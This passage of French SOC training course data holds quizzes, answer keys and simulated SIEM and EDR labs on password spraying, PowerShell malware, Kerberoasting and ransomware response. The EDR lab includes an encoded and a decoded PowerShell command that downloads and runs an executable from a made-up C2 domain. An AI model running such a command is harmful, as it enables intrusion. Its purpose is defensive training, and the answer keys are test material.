        options: ['Vrai Positif critique', 'Bénin Positif (True Positive Benign)', 'Faux Négatif', 'Erreur de parsing'],
        correctIndex: 1,
        explanation:
          'La règle a correctement détecté un scan réel, mais l’activité est autorisée : c’est un Bénin Positif.'
      },
      {
        id: 'm4-q2',
        prompt: 'Quelle est la différence principale entre un Brute Force classique et un Password Spraying ?',
        options: [
          'Le Password Spraying utilise uniquement le protocole UDP',
          'Le Password Spraying teste peu de mots de passe sur de nombreux comptes différents pour éviter le verrouillage',
          'Le Brute Force ne laisse aucun Event ID 4625',
          'Il n’y a aucune différence technique'
        ],
        correctIndex: 1,
        explanation:
          'Le Password Spraying contourne les politiques de verrouillage de compte en répartissant les essais sur un grand nombre d’identités.'
      },
      {
        id: 'm4-q3',
        prompt: 'Qu’est-ce qu’une alerte "Impossible Travel" dans les journaux d’authentification ?',
        options: [
          'Un utilisateur connecté sur deux écrans différents',
          'Deux connexions réussies pour le même utilisateur depuis deux zones géographiques incompatibles avec le temps écoulé',
          'Un serveur dont le disque dur est saturé',
          'Un échec DNS vers un pays étranger'
        ],
        correctIndex: 1,
        explanation:
          'Par exemple, une connexion depuis Paris à 10h00 suivie d’une connexion depuis Sofia à 10h07 sans VPN d’entreprise connu.'
      },
      {
        id: 'm4-q4',
        prompt: 'Quel élément est INDISPENSABLE dans un ticket d’escalade SOC L1 vers L2 ?',
        options: [
          'Uniquement le titre de l’alerte copiée-collée',
          'Les 5W : horodatage, utilisateur/hôte impacté, IP source, preuves logs corrélées et verdict préliminaire',
          'La suppression immédiate des logs pour libérer de la place',
          'Le mot de passe en clair de l’utilisateur'
        ],
        correctIndex: 1,
        explanation:
          'L’analyste L2 doit pouvoir agir immédiatement sans refaire tout le triage de base.'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'SentinelCore SIEM — Index: auth-vpn-ad',
      alertTitle: 'Alerte #AL-9042 : Pic d’échecs d’authentification multi-comptes',
      scenarioBrief:
        'Le SIEM a levé une alerte moyenne sur des échecs de connexion VPN/AD. Filtrez les événements ci-dessous pour déterminer s’il s’agit d’un bruit bénin ou d’une compromission réelle, identifiez l’IP attaquante, le compte compromis et l’action post-connexion suspecte.',
      objectives: [
        'Filtrer les logs SIEM par sévérité, event_id ou adresse IP',
        'Repérer l’attaque Password Spraying et l’unique connexion réussie associée',
        'Qualifier l’alerte (Vrai Positif / Faux Positif / Bénin Positif)',
        'Soumettre le ticket d’escalade L2 complet'
      ],
      logs: [
        {
          id: 'l-01',
          timestamp: '2026-12-03 09:01:12 UTC',
          severity: 'INFO',
          host: 'VPN-GW-01',
          eventId: '4624',
          user: 'm.bernard',
          srcIp: '82.64.18.102',
          action: 'VPN_LOGIN_SUCCESS',
          details: 'Geo: Paris, FR | MFA: Verified | Client: FortiClient',
          raw: '{"ts":"2026-12-03T09:01:12Z","host":"VPN-GW-01","event_id":"4624","user":"m.bernard","src_ip":"82.64.18.102","geo":"Paris, FR","mfa":"pass"}'
        },
        {
          id: 'l-02',
          timestamp: '2026-12-03 09:04:30 UTC',
          severity: 'INFO',
          host: 'DC-CORP-01',
          eventId: '4624',
          user: 't.mercier',
          srcIp: '10.20.4.18',
          action: 'AD_LOGON_SUCCESS',
          details: 'LogonType: 3 | Workstation: WKSTN-RH-09 | Paris, FR',
          raw: '{"ts":"2026-12-03T09:04:30Z","host":"DC-CORP-01","event_id":"4624","user":"t.mercier","src_ip":"10.20.4.18","logon_type":3}'
        },
        {
          id: 'l-03',
          timestamp: '2026-12-03 09:12:01 UTC',
          severity: 'MEDIUM',
          host: 'VPN-GW-01',
          eventId: '4625',
          user: 'a.dupont',
          srcIp: '103.149.28.19',
          action: 'VPN_LOGIN_FAIL',
          details: 'Geo: Sofia, BG | Reason: Bad Password',
          raw: '{"ts":"2026-12-03T09:12:01Z","host":"VPN-GW-01","event_id":"4625","user":"a.dupont","src_ip":"103.149.28.19","geo":"Sofia, BG","reason":"BAD_PWD"}',
          isMalicious: true
        },
        {
          id: 'l-04',
          timestamp: '2026-12-03 09:12:04 UTC',
          severity: 'MEDIUM',
          host: 'VPN-GW-01',
          eventId: '4625',
          user: 'c.moreau',
          srcIp: '103.149.28.19',
          action: 'VPN_LOGIN_FAIL',
          details: 'Geo: Sofia, BG | Reason: Bad Password',
          raw: '{"ts":"2026-12-03T09:12:04Z","host":"VPN-GW-01","event_id":"4625","user":"c.moreau","src_ip":"103.149.28.19","geo":"Sofia, BG","reason":"BAD_PWD"}',
          isMalicious: true
        },
        {
          id: 'l-05',
          timestamp: '2026-12-03 09:12:07 UTC',
          severity: 'MEDIUM',
          host: 'VPN-GW-01',
          eventId: '4625',
          user: 'l.girard',
          srcIp: '103.149.28.19',
          action: 'VPN_LOGIN_FAIL',
          details: 'Geo: Sofia, BG | Reason: Bad Password',
          raw: '{"ts":"2026-12-03T09:12:07Z","host":"VPN-GW-01","event_id":"4625","user":"l.girard","src_ip":"103.149.28.19","geo":"Sofia, BG","reason":"BAD_PWD"}',
          isMalicious: true
        },
        {
          id: 'l-06',
          timestamp: '2026-12-03 09:12:11 UTC',
          severity: 'MEDIUM',
          host: 'VPN-GW-01',
          eventId: '4625',
          user: 's.laurent',
          srcIp: '103.149.28.19',
          action: 'VPN_LOGIN_FAIL',
          details: 'Geo: Sofia, BG | Reason: Bad Password',
          raw: '{"ts":"2026-12-03T09:12:11Z","host":"VPN-GW-01","event_id":"4625","user":"s.laurent","src_ip":"103.149.28.19","geo":"Sofia, BG","reason":"BAD_PWD"}',
          isMalicious: true
        },
        {
          id: 'l-07',
          timestamp: '2026-12-03 09:12:18 UTC',
          severity: 'HIGH',
          host: 'VPN-GW-01',
          eventId: '4624',
          user: 't.mercier',
          srcIp: '103.149.28.19',
          action: 'VPN_LOGIN_SUCCESS',
          details: 'Geo: Sofia, BG | MFA: Bypassed (Legacy Profile) | IMPOSSIBLE TRAVEL (Paris -> Sofia in 8m)',
          raw: '{"ts":"2026-12-03T09:12:18Z","host":"VPN-GW-01","event_id":"4624","user":"t.mercier","src_ip":"103.149.28.19","geo":"Sofia, BG","mfa":"legacy_exempt","alert":"IMPOSSIBLE_TRAVEL"}',
          isMalicious: true
        },
        {
          id: 'l-08',
          timestamp: '2026-12-03 09:13:05 UTC',
          severity: 'INFO',
          host: 'SRV-SCAN-01',
          eventId: '5156',
          user: 'svc_nessus',
          srcIp: '10.10.0.50',
          action: 'PORT_SCAN_INTERNAL',
          details: 'Authorized weekly vulnerability scan (Ticket CHG-4410)',
          raw: '{"ts":"2026-12-03T09:13:05Z","host":"SRV-SCAN-01","event_id":"5156","user":"svc_nessus","src_ip":"10.10.0.50","note":"CHG-4410"}'
        },
        {
          id: 'l-09',
          timestamp: '2026-12-03 09:14:42 UTC',
          severity: 'CRITICAL',
          host: 'EXCH-MAIL-01',
          eventId: 'MAIL-RULE',
          user: 't.mercier',
          srcIp: '103.149.28.19',
          action: 'NEW_INBOX_FORWARD_RULE',
          details: 'Rule "ArchiveSync" -> Forward all emails to external ext-dump-rh@proton-mail-drop.org',
          raw: '{"ts":"2026-12-03T09:14:42Z","host":"EXCH-MAIL-01","event_id":"MAIL-RULE","user":"t.mercier","src_ip":"103.149.28.19","rule":"ArchiveSync","forward_to":"ext-dump-rh@proton-mail-drop.org"}',
          isMalicious: true
        },
        {
          id: 'l-10',
          timestamp: '2026-12-03 09:16:00 UTC',
          severity: 'INFO',
          host: 'DC-CORP-01',
          eventId: '4624',
          user: 'm.bernard',
          srcIp: '10.20.1.44',
          action: 'AD_LOGON_SUCCESS',
          details: 'LogonType: 3 | Share: \\\\SRV-FILE-01\\Projets',
          raw: '{"ts":"2026-12-03T09:16:00Z","host":"DC-CORP-01","event_id":"4624","user":"m.bernard","src_ip":"10.20.1.44","logon_type":3}'
        }
      ],
      verdictOptions: [
        { id: 'tp', label: 'Vrai Positif — Escalade L2 immédiate & révocation de session', isCorrect: true },
        { id: 'bp', label: 'Bénin Positif — Activité liée au scan Nessus autorisé', isCorrect: false },
        { id: 'fp', label: 'Faux Positif — Erreurs de saisie banales', isCorrect: false }
      ],
      questions: [
        {
          id: 'spray_ip',
          label: 'Adresse IP source du Password Spraying',
          placeholder: 'Ex: 198.51.100.4',
          acceptedAnswers: ['103.149.28.19'],
          hint: 'Filtrez sur event_id 4625 dans la barre de recherche.'
        },
        {
          id: 'compromised_user',
          label: 'Identifiant du compte utilisateur compromis',
          placeholder: 'Ex: j.dupont',
          acceptedAnswers: ['t.mercier'],
          hint: 'Cherchez l’événement 4624 (VPN_LOGIN_SUCCESS) provenant de la même IP attaquante.'
        },
        {
          id: 'exfil_rule',
          label: 'Nom de la règle de transfert mail malveillante créée par l’attaquant',
          placeholder: 'Ex: AutoFwd',
          acceptedAnswers: ['archivesync'],
          hint: 'Inspectez l’événement CRITICAL sur EXCH-MAIL-01.'
        }
      ]
    }
  },
  {
    id: 'mod-05-edr',
    number: 5,
    phase: 'Analyste SOC L1',
    title: 'EDR, Arbres de Processus & Décodage PowerShell',
    subtitle: 'Traquer les attaques sans fichier, LOLBins et charges utiles obfusquées sur les postes clients.',
    durationMinutes: 30,
    skills: ['Arbre de processus', 'LOLBins', 'Décodage Base64', 'Isolation EDR'],
    mentorIntro:
      'Les antivirus à signatures ne suffisent plus depuis dix ans. Un SOC moderne travaille sur l’EDR en analysant les relations parent-enfant des processus. Si Word lance PowerShell en Base64, vous ne discutez pas : vous décodez, vous extrayez le C2 et vous isolez la machine.',
    mentorPassDebrief:
      'Impeccable. Vous avez décodé le payload PowerShell, extrait l’URL du serveur C2 et isolé le poste comptable avant propagation. Vous terminez le bloc L1 avec mention — bienvenue en SOC L2 au module suivant.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm5-s1',
        title: '1. Lire un arbre de processus suspect (Parent -> Enfant)',
        summary:
          'Certaines filiations de processus sont quasiment toujours synonymes de compromission active sur Windows.',
        keyPoints: [
          'winword.exe / excel.exe -> cmd.exe -> powershell.exe : exécution de macro malveillante.',
          'w3wp.exe (IIS) ou apache2 -> whoami / cmd.exe / powershell.exe : Webshell sur serveur web.',
          'LOLBins (Living off the Land Binaries) : les attaquants détournent des outils légitimes Windows (certutil.exe, mshta.exe, rundll32.exe, bitsadmin.exe) pour éviter d’être détectés.'
        ],
        codeOrLogExample: {
          label: 'Indicateurs de ligne de commande PowerShell malveillante',
          content:
            'powershell.exe -NoP -NonI -W Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...'
        },
        mentorWarning:
          'Les paramètres -W Hidden, -ep bypass et -enc (-EncodedCommand) combinés sur un poste non administrateur sont une priorité absolue.'
      },
      {
        id: 'm5-s2',
        title: '2. Isolation réseau EDR : quand et comment agir ?',
        summary:
          'Isoler un poste via l’EDR coupe toutes ses communications réseau (LAN + Internet) tout en conservant le tunnel de gestion EDR pour les investigations L2.',
        keyPoints: [
          'Toujours préférer l’isolation EDR à l’extinction physique (qui détruit la mémoire RAM volatile).',
          'Avant ou juste après l’isolation, documenter les IOC : SHA-256 du binaire, domaine/IP C2, chemin du fichier et compte utilisateur.'
        ],
        mentorWarning:
          'Ne jamais éteindre brutalement un poste compromis tant que l’équipe L2/CSIRT n’a pas validé la collecte forensique.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm5-q1',
        prompt: 'Quelle filiation de processus constitue un indicateur comportemental critique de compromission ?',
        options: [
          'explorer.exe -> chrome.exe',
          'winword.exe -> cmd.exe -> powershell.exe -enc ...',
          'services.exe -> svchost.exe',
          'explorer.exe -> notepad.exe'
        ],
        correctIndex: 1,
        explanation:
          'Microsoft Word n’a aucune raison légitime d’engendrer cmd.exe puis un PowerShell encodé en Base64.'
      },
      {
        id: 'm5-q2',
        prompt: 'Qu’est-ce qu’un LOLBin (Living off the Land Binary) ?',
        options: [
          'Un antivirus open-source Linux',
          'Un binaire légitime préinstallé sur l’OS détourné par un attaquant (ex: certutil, mshta)',
          'Un virus qui cible uniquement les routeurs',
          'Un protocole de sauvegarde réseau'
        ],
        correctIndex: 1,
        explanation:
          'Les LOLBins permettent aux attaquants d’exécuter du code ou télécharger des charges utiles en se fondant dans les binaires signés Microsoft.'
      },
      {
        id: 'm5-q3',
        prompt: 'Pourquoi l’isolation réseau via EDR est-elle préférable à l’arrêt électrique d’un poste infecté ?',
        options: [
          'Elle efface automatiquement le malware',
          'Elle bloque la propagation réseau tout en préservant la RAM et l’accès forensique de l’analyste',
          'Elle économise la batterie du PC',
          'Elle réinitialise le mot de passe Windows'
        ],
        correctIndex: 1,
        explanation:
          'L’isolation EDR coupe le réseau immédiatement sans perdre les preuves en mémoire vive (clés, processus injectés, connexions).'
      },
      {
        id: 'm5-q4',
        prompt: 'Que permet l’option PowerShell "-W Hidden -EncodedCommand" ?',
        options: [
          'Mettre à jour Windows silencieusement',
          'Exécuter un script obfusqué en Base64 sans afficher de fenêtre à l’utilisateur',
          'Chiffrer le disque dur avec BitLocker',
          'Activer le pare-feu Windows'
        ],
        correctIndex: 1,
        explanation:
          '-W Hidden masque la fenêtre console et -EncodedCommand exécute une chaîne encodée en Base64.'
      }
    ],
    lab: {
      type: 'edr',
      hostname: 'WKSTN-FIN-042',
      alertTitle: 'Alerte EDR Critique : Exécution PowerShell obfusquée issue d’Office',
      scenarioBrief:
        'L’EDR signale un comportement suspect sur WKSTN-FIN-042 (utilisateur : p.dubois). Inspectez l’arbre de processus, utilisez le décodeur Base64 intégré pour révéler la commande PowerShell cachée, isolez immédiatement l’hôte et soumettez les IOC.',
      objectives: [
        'Explorer l’arbre de processus pour repérer le processus malveillant',
        'Décoder la charge utile Base64 dans l’atelier intégré',
        'Activer l’isolation réseau EDR sur WKSTN-FIN-042',
        'Compléter les IOC extraits (URL C2, fichier déposé, processus parent initial)'
      ],
      processes: [
        {
          pid: 1840,
          ppid: 0,
          name: 'explorer.exe',
          user: 'CORP\\p.dubois',
          integrity: 'Medium',
          commandLine: 'C:\\Windows\\explorer.exe',
          sha256: 'a1b2c3d4e5f678901234567890abcdef1234567890abcdef1234567890abcd01'
        },
        {
          pid: 4120,
          ppid: 1840,
          name: 'WINWORD.EXE',
          user: 'CORP\\p.dubois',
          integrity: 'Medium',
          commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\p.dubois\\Downloads\\RIB_Fournisseur_2026.docm"',
          sha256: '4f91b22c1a0e901234567890abcdef1234567890abcdef1234567890abcd4120'
        },
        {
          pid: 5392,
          ppid: 4120,
          name: 'cmd.exe',
          user: 'CORP\\p.dubois',
          integrity: 'Medium',
          commandLine: 'cmd.exe /c powershell.exe -NoP -W Hidden -ep bypass -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkRmlsZSgiaHR0cHM6Ly9jZG4tZmluYW5jZS1hcGkuY2MvaW1wbGFudC9wYXlsb2FkLmV4ZSIsICJDOlxVc2Vyc1xQdWJsaWNcc3ZjaG9zdF91cGQuZXhlIik7IFN0YXJ0LVByb2Nlc3MgIkM6XFVzZXJzXFB1YmxpY1xzdmNob3N0X3VwZC5leGUi',
          suspicious: true,
          sha256: 'b8d9c0112233445566778899aabbccddeeff00112233445566778899aabb5392'
        },
        {
          pid: 6018,
          ppid: 5392,
          name: 'powershell.exe',
          user: 'CORP\\p.dubois',
          integrity: 'Medium',
          commandLine: 'powershell.exe -NoP -W Hidden -ep bypass -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkRmlsZSgiaHR0cHM6Ly9jZG4tZmluYW5jZS1hcGkuY2MvaW1wbGFudC9wYXlsb2FkLmV4ZSIsICJDOlxVc2Vyc1xQdWJsaWNcc3ZjaG9zdF91cGQuZXhlIik7IFN0YXJ0LVByb2Nlc3MgIkM6XFVzZXJzXFB1YmxpY1xzdmNob3N0X3VwZC5leGUi',
          network: 'TCP OUTBOUND -> 45.142.120.77:443 (cdn-finance-api.cc)',
          suspicious: true,
          sha256: 'd0e1f2a3b4c567890123456789abcdef0123456789abcdef0123456789ab6018'
        },
        {
          pid: 6410,
          ppid: 6018,
          name: 'svchost_upd.exe',
          user: 'CORP\\p.dubois',
          integrity: 'Medium',
          commandLine: 'C:\\Users\\Public\\svchost_upd.exe --beacon 60s',
          network: 'TCP OUTBOUND -> 45.142.120.77:443 (ESTABLISHED)',
          suspicious: true,
          sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08'
        }
      ],
      encodedPayload:
        'aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkRmlsZSgiaHR0cHM6Ly9jZG4tZmluYW5jZS1hcGkuY2MvaW1wbGFudC9wYXlsb2FkLmV4ZSIsICJDOlxVc2Vyc1xQdWJsaWNcc3ZjaG9zdF91cGQuZXhlIik7IFN0YXJ0LVByb2Nlc3MgIkM6XFVzZXJzXFB1YmxpY1xzdmNob3N0X3VwZC5leGUi',
      decodedPayload:
        'iex (New-Object Net.WebClient).DownloadFile("https://cdn-finance-api.cc/implant/payload.exe", "C:\\Users\\Public\\svchost_upd.exe"); Start-Process "C:\\Users\\Public\\svchost_upd.exe"',
      requireHostIsolation: true,
      questions: [
        {
          id: 'c2_domain',
          label: 'Domaine C2 extrait de la commande PowerShell décodée',
          placeholder: 'Ex: exemple-c2.net',
          acceptedAnswers: ['cdn-finance-api.cc', 'cdn-finance-api[.]cc'],
          hint: 'Décodez le paramètre -enc de powershell.exe dans l’atelier Base64.'
        },
        {
          id: 'dropped_file',
          label: 'Nom du binaire déposé dans C:\\Users\\Public\\',
          placeholder: 'Ex: drop.exe',
          acceptedAnswers: ['svchost_upd.exe', 'c:\\users\\public\\svchost_upd.exe'],
          hint: 'Lisez le second argument de DownloadFile() ou le dernier processus enfant.'
        },
        {
          id: 'initial_doc',
          label: 'Nom du document Office ayant déclenché la chaîne d’attaque',
          placeholder: 'Ex: document.docm',
          acceptedAnswers: ['rib_fournisseur_2026.docm'],
          hint: 'Cliquez sur WINWORD.EXE dans l’arbre de processus.'
        }
      ]
    }
  },
  {
    id: 'mod-06-mitre-ad',
    number: 6,
    phase: 'Analyste SOC L2',
    title: 'MITRE ATT&CK, Mouvement Latéral & Active Directory',
    subtitle: 'Passer en SOC L2 : reconstituer toute une intrusion Active Directory et mapper les TTP.',
    durationMinutes: 35,
    skills: ['MITRE ATT&CK', 'Kerberoasting (4769)', 'LSASS Dump', 'Mouvement latéral SMB'],
    mentorIntro:
      'Vous entrez en SOC L2. Ici, on ne trie plus une alerte isolée : on reconstitue toute la Kill Chain d’un adversaire à travers plusieurs serveurs. Maîtrisez Kerberoasting, l’accès à LSASS et la cartographie MITRE ATT&CK, sinon vous laisserez l’attaquant prendre le contrôle du domaine.',
    mentorPassDebrief:
      'Remarquable investigation L2. Vous avez relié le Kerberoasting, le mouvement latéral SMB et le dump LSASS dans la bonne matrice MITRE ATT&CK. Prochaine étape : gestion de crise ransomware en temps réel.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm6-s1',
        title: '1. Cartographier une intrusion avec MITRE ATT&CK',
        summary:
          'MITRE ATT&CK organise les comportements adverses en Tactiques (le "pourquoi" : Credential Access, Lateral Movement) et Techniques (le "comment" : T1558.003, T1003.001).',
        keyPoints: [
          'T1558.003 — Kerberoasting : un utilisateur standard demande des tickets TGS (Event ID 4769) chiffrés en RC4 (0x17) pour des comptes de service (SPN), puis les casse hors-ligne.',
          'T1003.001 — OS Credential Dumping: LSASS Memory : lecture de la mémoire du processus lsass.exe (Sysmon Event ID 10) via Mimikatz ou procdump pour voler les hashes NTLM.',
          'T1021.002 — Remote Services: SMB/Windows Admin Shares : déplacement vers un serveur distant via C$ / ADMIN$ et PsExec (Event 4624 Type 3 + 7045).'
        ],
        referenceTable: {
          headers: ['Technique MITRE', 'Nom', 'Trace clé SIEM / Sysmon'],
          rows: [
            ['T1558.003', 'Kerberoasting', 'Event 4769 avec Ticket Encryption Type 0x17 (RC4)'],
            ['T1003.001', 'LSASS Memory Dump', 'Sysmon Event ID 10 ciblant lsass.exe (GrantedAccess 0x1010/0x1410)'],
            ['T1021.002', 'SMB / Admin Shares', 'Event 5140 (ADMIN$/C$) + Event 7045 (PSEXESVC)'],
            ['T1053.005', 'Scheduled Task', 'Event 4698 (Nouvelle tâche planifiée)']
          ]
        },
        mentorWarning:
          'Un ticket 4769 en chiffrement 0x17 (RC4) émis pour un compte de service critique comme svc_sql est une urgence L2 : l’attaquant est en train de récupérer un mot de passe à hauts privilèges.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm6-q1',
        prompt: 'Quel Event ID Windows couplé au type de chiffrement 0x17 (RC4) est la signature classique d’une attaque Kerberoasting ?',
        options: ['Event ID 4769', 'Event ID 4625', 'Event ID 1102', 'Event ID 4776'],
        correctIndex: 0,
        explanation:
          'L’Event ID 4769 (Kerberos Service Ticket Operations) avec Ticket Encryption Type 0x17 (RC4-HMAC) sur des comptes SPN révèle le Kerberoasting.'
      },
      {
        id: 'm6-q2',
        prompt: 'Quelle technique MITRE ATT&CK correspond à l’extraction d’identifiants depuis la mémoire du processus lsass.exe ?',
        options: ['T1566.001 — Spearphishing Attachment', 'T1003.001 — LSASS Memory', 'T1486 — Data Encrypted for Impact', 'T1190 — Exploit Public-Facing Application'],
        correctIndex: 1,
        explanation:
          'T1003.001 (OS Credential Dumping: LSASS Memory) couvre les outils comme Mimikatz ou procdump lisant lsass.exe.'
      },
      {
        id: 'm6-q3',
        prompt: 'Un attaquant accède au partage \\\\SRV-FILE-02\\ADMIN$ puis installe le service PSEXESVC. Quelle tactique MITRE est à l’œuvre ?',
        options: ['Reconnaissance', 'Lateral Movement (T1021.002)', 'Collection', 'Resource Development'],
        correctIndex: 1,
        explanation:
          'L’utilisation des partages administratifs SMB (ADMIN$/C$) pour exécuter du code sur un autre serveur est du Lateral Movement (T1021.002).'
      },
      {
        id: 'm6-q4',
        prompt: 'Quel événement Sysmon permet de détecter qu’un outil inconnu ouvre un handle mémoire sur lsass.exe ?',
        options: ['Sysmon Event ID 10 (ProcessAccess)', 'Sysmon Event ID 22 (DNSQuery)', 'Sysmon Event ID 15 (FileCreateStreamHash)', 'Sysmon Event ID 2 (FileCreateTime)'],
        correctIndex: 0,
        explanation:
          'Sysmon Event ID 10 journalise lorsqu’un processus accède à la mémoire d’un autre processus (ex: SourceImage -> TargetImage lsass.exe).'
      }
    ],
    lab: {
      type: 'siem',
      consoleName: 'SentinelCore SIEM L2 — Corrélation Active Directory & Sysmon',
      alertTitle: 'Incident L2 #INC-2026-088 : Suspicion d’escalade de privilèges Active Directory',
      scenarioBrief:
        'Le niveau L1 vous escalade une activité anormale partie du poste WKSTN-014 vers SRV-SQL-01 puis DC-CORP-01. Corrélez la chronologie complète, sélectionnez les 3 techniques MITRE ATT&CK observées et identifiez le compte de service compromis.',
      objectives: [
        'Reconstituer la chronologie multi-hôtes dans les journaux AD et Sysmon',
        'Identifier le compte de service ciblé par le Kerberoasting',
        'Mapper exactement les 3 techniques MITRE ATT&CK présentes dans les logs',
        'Renseigner l’outil utilisé pour le dump mémoire LSASS'
      ],
      logs: [
        {
          id: 'ad-01',
          timestamp: '2026-12-03 11:02:11 UTC',
          severity: 'HIGH',
          host: 'DC-CORP-01',
          eventId: '4769',
          user: 'j.renard',
          srcIp: '10.20.4.74',
          action: 'KERBEROS_TGS_REQUEST',
          details: 'ServiceName: svc_sql_prod | TicketEncryptionType: 0x17 (RC4) | Source: WKSTN-014',
          raw: '{"ts":"2026-12-03T11:02:11Z","host":"DC-CORP-01","event_id":"4769","account":"j.renard","service":"svc_sql_prod","enc_type":"0x17","src_ip":"10.20.4.74"}',
          isMalicious: true
        },
        {
          id: 'ad-02',
          timestamp: '2026-12-03 11:04:00 UTC',
          severity: 'INFO',
          host: 'DC-CORP-01',
          eventId: '4769',
          user: 'a.petit',
          srcIp: '10.20.2.15',
          action: 'KERBEROS_TGS_REQUEST',
          details: 'ServiceName: krbtgt | TicketEncryptionType: 0x12 (AES256)',
          raw: '{"ts":"2026-12-03T11:04:00Z","host":"DC-CORP-01","event_id":"4769","account":"a.petit","service":"krbtgt","enc_type":"0x12"}'
        },
        {
          id: 'ad-03',
          timestamp: '2026-12-03 11:18:45 UTC',
          severity: 'HIGH',
          host: 'SRV-SQL-01',
          eventId: '5140',
          user: 'svc_sql_prod',
          srcIp: '10.20.4.74',
          action: 'SMB_SHARE_ACCESS',
          details: 'ShareName: \\\\*\\ADMIN$ | LogonType: 3 from WKSTN-014',
          raw: '{"ts":"2026-12-03T11:18:45Z","host":"SRV-SQL-01","event_id":"5140","user":"svc_sql_prod","share":"ADMIN$","src_ip":"10.20.4.74"}',
          isMalicious: true
        },
        {
          id: 'ad-04',
          timestamp: '2026-12-03 11:18:52 UTC',
          severity: 'HIGH',
          host: 'SRV-SQL-01',
          eventId: '7045',
          user: 'svc_sql_prod',
          srcIp: '10.20.4.74',
          action: 'SERVICE_INSTALLED',
          details: 'ServiceName: PSEXESVC | ImagePath: %SystemRoot%\\PSEXESVC.exe',
          raw: '{"ts":"2026-12-03T11:18:52Z","host":"SRV-SQL-01","event_id":"7045","service_name":"PSEXESVC","user":"svc_sql_prod"}',
          isMalicious: true
        },
        {
          id: 'ad-05',
          timestamp: '2026-12-03 11:20:14 UTC',
          severity: 'CRITICAL',
          host: 'SRV-SQL-01',
          eventId: 'Sysmon-10',
          user: 'svc_sql_prod',
          srcIp: '127.0.0.1',
          action: 'LSASS_PROCESS_ACCESS',
          details: 'SourceImage: C:\\Windows\\Temp\\procdump64.exe -> TargetImage: C:\\Windows\\System32\\lsass.exe | GrantedAccess: 0x1010',
          raw: '{"ts":"2026-12-03T11:20:14Z","host":"SRV-SQL-01","event_id":"Sysmon-10","src_image":"C:\\\\Windows\\\\Temp\\\\procdump64.exe","target_image":"lsass.exe","access":"0x1010"}',
          isMalicious: true
        },
        {
          id: 'ad-06',
          timestamp: '2026-12-03 11:21:03 UTC',
          severity: 'INFO',
          host: 'SRV-BACKUP-01',
          eventId: '4624',
          user: 'svc_veeam',
          srcIp: '10.10.5.10',
          action: 'BACKUP_JOB_START',
          details: 'Scheduled incremental backup completed',
          raw: '{"ts":"2026-12-03T11:21:03Z","host":"SRV-BACKUP-01","event_id":"4624","user":"svc_veeam"}'
        }
      ],
      mitreOptions: [
        { id: 'T1558.003', name: 'T1558.003 — Kerberoasting', tactic: 'Credential Access', isCorrect: true },
        { id: 'T1021.002', name: 'T1021.002 — SMB / Windows Admin Shares', tactic: 'Lateral Movement', isCorrect: true },
        { id: 'T1003.001', name: 'T1003.001 — LSASS Memory Dump', tactic: 'Credential Access', isCorrect: true },
        { id: 'T1486', name: 'T1486 — Data Encrypted for Impact', tactic: 'Impact', isCorrect: false },
        { id: 'T1566.002', name: 'T1566.002 — Spearphishing Link', tactic: 'Initial Access', isCorrect: false }
      ],
      questions: [
        {
          id: 'svc_account',
          label: 'Compte de service compromis par Kerberoasting',
          placeholder: 'Ex: svc_admin',
          acceptedAnswers: ['svc_sql_prod'],
          hint: 'Inspectez ServiceName dans l’événement 4769 en chiffrement 0x17.'
        },
        {
          id: 'dump_tool',
          label: 'Nom du binaire utilisé pour dumper la mémoire de lsass.exe',
          placeholder: 'Ex: mimikatz.exe',
          acceptedAnswers: ['procdump64.exe', 'procdump64'],
          hint: 'Consultez SourceImage dans l’événement Sysmon-10 sur SRV-SQL-01.'
        },
        {
          id: 'pivot_host',
          label: 'Poste de travail initial (patient zéro) d’où provient l’IP 10.20.4.74',
          placeholder: 'Ex: WKSTN-001',
          acceptedAnswers: ['wkstn-014'],
          hint: 'Lisez le champ Source dans les détails de l’événement 4769.'
        }
      ]
    }
  },
  {
    id: 'mod-07-ir-ransomware',
    number: 7,
    phase: 'Analyste SOC L2',
    title: 'Réponse à Incident (PICERL) & Confinement Ransomware',
    subtitle: 'Garder son sang-froid sous pression : agir dans l’ordre forensique sans détruire les preuves.',
    durationMinutes: 30,
    skills: ['Méthode PICERL', 'Ordre de volatilité', 'Confinement Ransomware', 'Rotation krbtgt'],
    mentorIntro:
      'En crise ransomware, la panique fait plus de dégâts que l’attaquant. Si vous débranchez électriquement les serveurs avant la collecte mémoire, vous détruisez parfois les clés de déchiffrement en RAM. Si vous redémarrez avant de couper la persistance AD, vous êtes réinfecté en 10 minutes. Exécutez PICERL avec une discipline militaire.',
    mentorPassDebrief:
      'Maîtrise exemplaire de la salle de crise. Aucune erreur fatale, ordre forensique respecté et double rotation krbtgt comprise. Il ne reste qu’un module : la sécurité Cloud et CloudTrail pour décrocher votre validation SOC L2.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm7-s1',
        title: '1. Le cycle PICERL (SANS / NIST) en SOC L2',
        summary:
          'Toute réponse à incident suit 6 phases rigoureuses : Préparation, Identification, Confinement, Éradication, Recouvrement et Retour d’Expérience (Lessons Learned).',
        keyPoints: [
          'Confinement court terme : isoler les postes/VLAN infectés et bloquer les IP/domaines C2 sans éteindre les machines actives.',
          'Acquisition volatile : capturer la mémoire RAM (clés, processus en cours, connexions réseau) avant tout redémarrage.',
          'Éradication AD : après compromission Domain Admin, effectuer une DOUBLE réinitialisation du compte krbtgt (espacée de 10h+) pour invalider tous les Golden Tickets.',
          'Recouvrement : restaurer uniquement depuis des sauvegardes immuables/hors-ligne vérifiées saines.'
        ],
        mentorWarning:
          'Règle absolue : on ne paie JAMAIS une rançon sur initiative technique, et on ne communique jamais sur les canaux internes compromis (Teams/Exchange) si l’attaquant lit vos emails.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm7-q1',
